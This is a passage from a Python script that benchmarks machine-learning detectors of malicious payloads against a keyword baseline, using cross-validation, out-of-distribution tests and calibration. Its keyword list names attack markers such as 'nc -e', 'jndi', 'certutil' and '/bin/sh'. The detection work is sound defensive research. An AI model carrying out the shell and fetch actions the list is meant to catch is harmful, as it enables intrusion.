                             ("clf", RandomForestClassifier(n_estimators=100, max_depth=16, random_state=42, n_jobs=1))])
        elif model_type == "logistic_regression":
            union = FeatureUnion([
                ("word_tfidf", TfidfVectorizer(analyzer="word", ngram_range=(1, 2), max_features=1500, min_df=1)),
                ("char_tfidf", TfidfVectorizer(analyzer="char_wb", ngram_range=(2, 4), max_features=3000, min_df=1))
            ])
            return Pipeline([("features", union), ("clf", LogisticRegression(max_iter=500, random_state=42))])
        elif model_type == "multinomial_nb":
            union = FeatureUnion([
                ("word_tfidf", TfidfVectorizer(analyzer="word", ngram_range=(1, 2), max_features=1500, min_df=1)),
                ("char_tfidf", TfidfVectorizer(analyzer="char_wb", ngram_range=(2, 4), max_features=3000, min_df=1))
            ])
            return Pipeline([("features", union), ("clf", MultinomialNB(alpha=0.1))])
        else:
            raise ValueError(f"Unknown model_type {model_type}")

    HEURISTIC_KEYWORDS = ["jndi", "ldap", "/bin/sh", "hydra", "select", "drop", "curl", "wget", "bash", "eval", "powershell", "certutil", "nc -e", "union", "<script"]

    # 3. Stratified 5-Fold Cross Validation with In-Fold Preprocessing
    print("\n[+] Executing Stratified 5-Fold Cross-Validation with Strict In-Fold Preprocessing...")
    skf = StratifiedKFold(n_splits=5, shuffle=True, random_state=42)

    model_names = [
        ("Production Random Forest (Hybrid N-Grams)", "rf_hybrid"),
        ("Ablation: Char Subwords Only (No Word N-Grams)", "rf_char_only"),
        ("Ablation: Word N-Grams Only (No Subwords)", "rf_word_only"),
        ("Alternative: Logistic Regression (Full Representation)", "logistic_regression"),
        ("Alternative: Multinomial Naive Bayes (Full Representation)", "multinomial_nb"),
        ("Baseline: Heuristic Regex Rules (Zero ML)", "heuristics")
    ]

    cv_results_summary = {}
    cv_detailed_metrics = {}

    for label_desc, model_key in model_names:
        fold_prec, fold_rec, fold_f1, fold_roc, fold_pr, fold_brier = [], [], [], [], [], []
        fold_ben_f1 = []
        cm_total = np.zeros((2, 2), dtype=int)

        for train_idx, val_idx in skf.split(X_core, y_core):
            X_tr, X_val = X_core[train_idx], X_core[val_idx]
            y_tr, y_val = y_core[train_idx], y_core[val_idx]

            if model_key == "heuristics":
                preds = np.array([1 if any(kw in t.lower() for kw in HEURISTIC_KEYWORDS) else 0 for t in X_val])
                probs = preds.astype(float)
            else:
                pipe = get_pipeline(model_key)
                # FeatureUnion & TF-IDF fitted strictly on training fold:
                pipe.fit(X_tr, y_tr)
                preds = pipe.predict(X_val)
                probs = pipe.predict_proba(X_val)[:, 1]

            p, r, f1, _ = precision_recall_fscore_support(y_val, preds, average="binary", zero_division=0)
            p_all, r_all, f1_all, _ = precision_recall_fscore_support(y_val, preds, labels=[0, 1], zero_division=0)

            fold_prec.append(p)
            fold_rec.append(r)
            fold_f1.append(f1)
            fold_ben_f1.append(f1_all[0])
            fold_roc.append(roc_auc_score(y_val, probs))
            fold_pr.append(average_precision_score(y_val, probs))
            fold_brier.append(brier_score_loss(y_val, probs))
            cm_total += confusion_matrix(y_val, preds, labels=[0, 1])

        cv_results_summary[model_key] = {
            "name": label_desc,
            "precision_ci": compute_metric_ci(fold_prec),
            "recall_ci": compute_metric_ci(fold_rec),
            "f1_ci": compute_metric_ci(fold_f1),
            "benign_f1_ci": compute_metric_ci(fold_ben_f1),
            "roc_auc_ci": compute_metric_ci(fold_roc),
            "pr_auc_ci": compute_metric_ci(fold_pr),
            "brier_score_mean": round(float(np.mean(fold_brier)), 4),
            "aggregated_confusion_matrix": {
                "tn": int(cm_total[0, 0]),
                "fp": int(cm_total[0, 1]),
                "fn": int(cm_total[1, 0]),
                "tp": int(cm_total[1, 1])
            }
        }

    # Print 5-Fold Summary
    print("\n-------------------------------------------------------------------------------------------------------------------")
    print(f"{'Model Architecture':<42} | {'Precision (95% CI)':<20} | {'Recall (95% CI)':<20} | {'F1-Score (95% CI)':<20} | {'ROC-AUC':<8}")
    print("-------------------------------------------------------------------------------------------------------------------")
    for key, data in cv_results_summary.items():
        p_str = f"{data['precision_ci']['mean']}% [{data['precision_ci']['ci_95_lower']}-{data['precision_ci']['ci_95_upper']}]"
        r_str = f"{data['recall_ci']['mean']}% [{data['recall_ci']['ci_95_lower']}-{data['recall_ci']['ci_95_upper']}]"
        f_str = f"{data['f1_ci']['mean']}% [{data['f1_ci']['ci_95_lower']}-{data['f1_ci']['ci_95_upper']}]"
        print(f"{data['name'][:42]:<42} | {p_str:<20} | {r_str:<20} | {f_str:<20} | {data['roc_auc_ci']['mean']/100:>7.4f}")
    print("-------------------------------------------------------------------------------------------------------------------")

    # 4. Fit Production Random Forest Pipeline on Full Core Dataset
    print("\n[+] Fitting Production Pipeline on Core Dataset for Out-of-Distribution (OOD) Testing...")
    prod_pipe = get_pipeline("rf_hybrid")
    prod_pipe.fit(X_core, y_core)

    # 5. Feature Importance Extraction
    print("\n[+] Extracting Model Gini Feature Importances...")
    clf = prod_pipe.named_steps["clf"]
    union = prod_pipe.named_steps["features"]
    feature_names = union.get_feature_names_out()
    importances = clf.feature_importances_
    sorted_idx = np.argsort(importances)[::-1]

    top_features = []
    for rank, idx in enumerate(sorted_idx[:30], 1):
        top_features.append({
            "rank": rank,
            "feature": str(feature_names[idx]),
            "importance": round(float(importances[idx]), 5)
        })

    # Save Feature Importance CSV
    feat_csv = RESULTS_DIR / "feature_importance.csv"
    with open(feat_csv, "w", newline="", encoding="utf-8") as f:
        writer = csv.DictWriter(f, fieldnames=["rank", "feature", "importance"])
        writer.writeheader()
        writer.writerows(top_features)

    # 6. Expanded Out-of-Distribution (OOD) Generalization Test (N=120)
    print("\n[+] Evaluating Model Generalization on Expanded 120-Sample OOD Benchmark...")
    ood_texts = [s["payload"] for s in EXPANDED_OOD_DATASET]
    ood_labels = np.array([s["label"] for s in EXPANDED_OOD_DATASET])
    ood_families = [s["family"] for s in EXPANDED_OOD_DATASET]

    ood_probs = prod_pipe.predict_proba(ood_texts)[:, 1]
    ood_preds = (ood_probs >= 0.5).astype(int)

    ood_heur_preds = np.array([1 if any(kw in t.lower() for kw in HEURISTIC_KEYWORDS) else 0 for t in ood_texts])

    p_ood, r_ood, f1_ood, _ = precision_recall_fscore_support(ood_labels, ood_preds, average="binary", zero_division=0)
    roc_ood = roc_auc_score(ood_labels, ood_probs)
    pr_ood = average_precision_score(ood_labels, ood_probs)
    cm_ood = confusion_matrix(ood_labels, ood_preds, labels=[0, 1])

    hp_ood, hr_ood, hf1_ood, _ = precision_recall_fscore_support(ood_labels, ood_heur_preds, average="binary", zero_division=0)
    hroc_ood = roc_auc_score(ood_labels, ood_heur_preds.astype(float))

    print(f"[*] Expanded OOD Evaluation (N={len(EXPANDED_OOD_DATASET)} samples: 70 Attacks, 50 Benign):")
    print(f"    - Random Forest (ML) OOD Precision : {p_ood*100:.2f}% (vs Heuristics: {hp_ood*100:.2f}%)")
    print(f"    - Random Forest (ML) OOD Recall    : {r_ood*100:.2f}% (vs Heuristics: {hr_ood*100:.2f}%)")
    print(f"    - Random Forest (ML) OOD F1-Score  : {f1_ood*100:.2f}% (vs Heuristics: {hf1_ood*100:.2f}%)")
    print(f"    - Random Forest (ML) OOD ROC-AUC   : {roc_ood:.4f} (vs Heuristics: {hroc_ood:.4f})")
    print(f"    - Absolute ML Detection Lift       : +{(r_ood - hr_ood)*100:.2f}% Recall advantage over static rules")

    # 7. Attack-Family-Wise Generalization Breakdown
    family_breakdown = {}
    false_positives = []
    false_negatives = []

    for i, s in enumerate(EXPANDED_OOD_DATASET):
        fam = s["family"]
        lbl = s["label"]
        pred = ood_preds[i]
        prob = float(ood_probs[i])

        if fam not in family_breakdown:
            family_breakdown[fam] = {"total": 0, "correct": 0, "predicted_malicious": 0, "mean_prob": []}

        family_breakdown[fam]["total"] += 1
        family_breakdown[fam]["mean_prob"].append(prob)
        if pred == lbl:
            family_breakdown[fam]["correct"] += 1
        if pred == 1:
            family_breakdown[fam]["predicted_malicious"] += 1

        if lbl == 0 and pred == 1:
            false_positives.append({"family": fam, "prob": round(prob, 4), "payload": s["payload"][:120]})
        elif lbl == 1 and pred == 0:
            false_negatives.append({"family": fam, "prob": round(prob, 4), "payload": s["payload"][:120]})

    for fam in family_breakdown:
        tot = family_breakdown[fam]["total"]
        cor = family_breakdown[fam]["correct"]
        family_breakdown[fam]["accuracy_percent"] = round((cor / tot) * 100, 2)
        family_breakdown[fam]["mean_confidence"] = round(float(np.mean(family_breakdown[fam]["mean_prob"])), 4)
        del family_breakdown[fam]["mean_prob"]

    # 8. Threshold Sensitivity Analysis
    print("\n[+] Performing Threshold Sensitivity Analysis (Tau: 0.10 -> 0.90)...")
    threshold_data = []
    for tau in np.arange(0.10, 0.95, 0.05):
        tau = round(float(tau), 2)
        tau_preds = (ood_probs >= tau).astype(int)
        tp = int(np.sum((ood_labels == 1) & (tau_preds == 1)))
        fp = int(np.sum((ood_labels == 0) & (tau_preds == 1)))
        tn = int(np.sum((ood_labels == 0) & (tau_preds == 0)))
        fn = int(np.sum((ood_labels == 1) & (tau_preds == 0)))

        prec = tp / max(1, tp + fp)
        rec = tp / max(1, tp + fn)
        f1 = 2 * (prec * rec) / max(1e-6, prec + rec)
        fpr = fp / max(1, fp + tn)

        threshold_data.append({
            "threshold": tau,
            "precision": round(prec * 100, 2),
            "recall": round(rec * 100, 2),
            "f1_score": round(f1 * 100, 2),
            "false_positive_rate": round(fpr * 100, 2),
            "tp": tp, "fp": fp, "tn": tn, "fn": fn
        })

    thresh_csv = RESULTS_DIR / "threshold_sensitivity.csv"
    with open(thresh_csv, "w", newline="", encoding="utf-8") as f:
        writer = csv.DictWriter(f, fieldnames=["threshold", "precision", "recall", "f1_score", "false_positive_rate", "tp", "fp", "tn", "fn"])
        writer.writeheader()
        writer.writerows(threshold_data)

    # 9. Calibration Analysis
    prob_true, prob_pred = calibration_curve(ood_labels, ood_probs, n_bins=5, strategy="uniform")
    brier_ood = float(brier_score_loss(ood_labels, ood_probs))
    ece = float(np.mean(np.abs(prob_true - prob_pred))) if len(prob_true) > 0 else 0.0

    calibration_results = {
        "brier_score": round(brier_ood, 4),
        "expected_calibration_error": round(ece, 4),
        "calibration_bins": [
            {"mean_predicted_prob": round(float(p), 4), "true_frequency": round(float(t), 4)}
            for p, t in zip(prob_pred, prob_true)
        ]
    }

    # 10. Save Master JSON Benchmark
    master_output = {
        "timestamp": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S"),
        "audit_metadata": {
            "core_dataset_size": len(X_core),
            "malicious_samples": num_mal,
            "benign_samples": num_ben,
            "near_duplicates_pruned": near_dups_dropped,
            "expanded_ood_samples": len(EXPANDED_OOD_DATASET),
            "ood_attacks": int(np.sum(ood_labels == 1)),
            "ood_benign": int(np.sum(ood_labels == 0))
        },
        "stratified_5fold_cross_validation": cv_results_summary,
        "expanded_ood_evaluation": {
            "random_forest_metrics": {
                "precision": round(p_ood * 100, 2),
                "recall": round(r_ood * 100, 2),
                "f1_score": round(f1_ood * 100, 2),
                "roc_auc": round(roc_ood, 4),
                "pr_auc": round(pr_ood, 4),
                "confusion_matrix": {
                    "tn": int(cm_ood[0, 0]),
                    "fp": int(cm_ood[0, 1]),
                    "fn": int(cm_ood[1, 0]),
                    "tp": int(cm_ood[1, 1])
                }
            },
            "heuristic_baseline_metrics": {
                "precision": round(hp_ood * 100, 2),
                "recall": round(hr_ood * 100, 2),
                "f1_score": round(hf1_ood * 100, 2),
                "roc_auc": round(hroc_ood, 4)
            },
            "detection_lift_over_heuristics": round((r_ood - hr_ood) * 100, 2),
            "family_breakdown": family_breakdown,
            "calibration": calibration_results,
            "false_positives": false_positives,
            "false_negatives": false_negatives
        },
        "top_feature_importances": top_features[:20]
    }

    out_json = RESULTS_DIR / "scientific_ml_rigorous_benchmark.json"
    with open(out_json, "w", encoding="utf-8") as f:
        json.dump(master_output, f, indent=2)

    print(f"\n[+] Master Rigorous ML Benchmark Saved to: {out_json}")
    print(f"[+] Feature Importance CSV Saved to: {feat_csv}")
    print(f"[+] Threshold Sensitivity CSV Saved to: {thresh_csv}")
    print("✅ Phase B Rigorous Scientific ML Evaluation Completed Successfully.")

    return master_output

if __name__ == "__main__":
    run_scientific_evaluation()
